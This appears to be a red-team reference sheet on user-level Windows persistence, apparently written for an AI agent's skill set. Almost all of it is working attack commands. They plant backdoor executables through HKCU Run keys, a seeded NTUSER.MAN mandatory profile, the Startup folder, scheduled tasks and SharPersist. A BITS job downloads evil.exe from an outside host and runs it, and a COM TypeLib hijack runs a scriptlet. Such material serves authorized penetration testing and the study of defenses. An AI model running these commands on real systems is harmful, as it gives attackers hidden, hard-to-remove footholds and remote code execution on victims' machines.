# Windows Persistence — User-Level

User-context re-entry: HKCU Run keys (incl. NTUSER.MAN mandatory-profile seeding), Startup folder, user scheduled tasks, BITS jobs, COM TypeLib hijacking. Each planted item is a `state-change` gate (`rules/core.md` §2). Elevated and RDP variants: `references/windows-persistence-elevated.md` / `references/windows-persistence-rdp.md`.

## User-Level Persistence

### Registry HKCU Run Keys

A `REG_SZ` value in `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`
executes on every user login. `RunOnce` fires once then deletes itself:

```powershell
reg add "HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run" /v Evil /t REG_SZ /d "C:\Users\user\backdoor.exe"
reg add "HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\RunOnce" /v Evil /t REG_SZ /d "C:\Users\user\backdoor.exe"
```

Using SharPersist:

```powershell
SharPersist -t reg -c "C:\Windows\System32\cmd.exe" -a "/c calc.exe" -k "hkcurun" -v "Test Stuff" -m add
SharPersist -t reg -c "C:\Windows\System32\cmd.exe" -a "/c calc.exe" -k "logonscript" -m add
```

#### NTUSER.MAN Mandatory Profile Trick

Seed the hive offline via `NTUSER.MAN` (loaded as a mandatory profile at logon) instead of modifying live HKCU keys:

1. Export the target user's `HKCU` hive (`reg export HKCU exported.reg`)
2. Add persistence entries (Run keys, etc.) to the exported `.reg` file
3. Convert to a binary hive using [praetorian-inc/swarmer](https://github.com/praetorian-inc/swarmer):

```powershell
swarmer.exe --startup-key "Updater" --startup-value "C:\Path\To\payload.exe" exported.reg NTUSER.MAN
```

4. Drop the resulting `NTUSER.MAN` into `%USERPROFILE%\`

On the next logon, Windows loads this hive automatically. Side effects:
the profile becomes a mandatory profile (session-time registry changes
are discarded at logoff), and removing the persistence requires admin
privileges to delete `NTUSER.MAN`.

### Startup Folder

A batch script in the user's Startup folder runs at login:

```powershell
# Drop a script into the user Startup folder
C:\Users\Username\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\backdoor.bat
# content: start /b C:\Users\Username\AppData\Local\Temp\backdoor.exe
```

### Scheduled Tasks (User Context)

```powershell
# Create a one-time task
schtasks /create /sc ONCE /st 00:00 /tn "Device-Synchronize" /tr C:\Temp\revshell.exe
schtasks /run /tn "Device-Synchronize"

# PowerShell — trigger at user logon
$A = New-ScheduledTaskAction -Execute "cmd.exe" -Argument "/c C:\Users\Rasta\AppData\Local\Temp\backdoor.exe"
$T = New-ScheduledTaskTrigger -AtLogOn -User "Rasta"
$P = New-ScheduledTaskPrincipal "Rasta"
$S = New-ScheduledTaskSettingsSet
$D = New-ScheduledTask -Action $A -Trigger $T -Principal $P -Settings $S
Register-ScheduledTask Backdoor -InputObject $D

# SharPersist — backdoor an existing task or create a new one
SharPersist -t schtaskbackdoor -c "C:\Windows\System32\cmd.exe" -a "/c calc.exe" -n "Something Cool" -m add
SharPersist -t schtask -c "C:\Windows\System32\cmd.exe" -a "/c calc.exe" -n "Some Task" -m add -o hourly
```

### BITS Jobs

Background Intelligent Transfer Service jobs survive reboots and can
trigger a notification command when the transfer completes (or fails):

```powershell
bitsadmin /create backdoor
bitsadmin /addfile backdoor "http://10.10.10.10/evil.exe" "C:\tmp\evil.exe"
bitsadmin /SetNotifyCmdLine backdoor C:\tmp\evil.exe NUL
bitsadmin /SetMinRetryDelay "backdoor" 60
bitsadmin /resume backdoor
```

### COM TypeLib Hijacking

Use procmon to find `RegOpenKey` operations with `NAME NOT FOUND` status
from `explorer.exe` — these are TypeLib CLSIDs that explorer tries to
load but does not find, meaning a user-writable registry entry can hijack
them to execute a scriptlet every time explorer runs:

```
Path: HKCU\Software\Classes\TypeLib\{CLSID}\1.1\0\win64
Name: (Default)
Type: REG_SZ
Value: script:C:\1.sct
```
